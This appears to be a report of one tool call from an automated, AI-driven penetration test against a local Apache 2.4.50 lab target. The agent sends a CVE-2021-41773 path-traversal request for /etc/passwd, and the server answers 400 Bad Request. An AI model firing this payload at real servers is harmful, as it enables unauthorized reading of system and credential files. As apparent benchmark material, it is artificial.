# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Identifier**: cve_2021_41773_single_encoding
- **Call ID**: 3IfOZD5jkecg7WP5pCNnJ9H79qP

## Parameters

Parameter generation took **3.30s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "cve_2021_41773_single_encoding_traversal",
  "params": {
    "https": "auto",
    "timeout": 10,
    "redirect-times": 0,
    "keyword": "root:x:0:0",
    "show-request": "yes"
  }
}
```

<|TOOL_PARAM_packet_ANDWr|>
GET /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd HTTP/1.1
Host: 127.0.0.1:32796
User-Agent: Mozilla/5.0
Accept: */*

<|TOOL_PARAM_packet_END_ANDWr|>
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: root:x:0:0
method: GET
packet: |
    GET /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd HTTP/1.1
    Host: 127.0.0.1:32796
    User-Agent: Mozilla/5.0
    Accept: */*
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32796/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd (https=false)
[info] request packet (121 bytes):
GET /icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd HTTP/1.1
Host: 127.0.0.1:32796
User-Agent: Mozilla/5.0
Accept: */*


[info] remote 127.0.0.1:32796 is open
[info] dns: 119ns, connect: 212.909µs, server: 1.0043ms, total: 1.790203ms
[info] response: HTTP/1.1 400 Bad Request (body size: 226)
[info] request packet [size:121] saved to /home/djx/yakit-projects/temp/http-request-1935905815.txt
[info] response packet [size:406] saved to /home/djx/yakit-projects/temp/http-response-1219215272.txt
[info] response packet (406 bytes):
HTTP/1.1 400 Bad Request
Date: Thu, 03 Dec 2026 04:56:56 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 226

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
</body></html>

[info] searching keyword pattern: root:x:0:0
``````````

## STDERR

(empty)
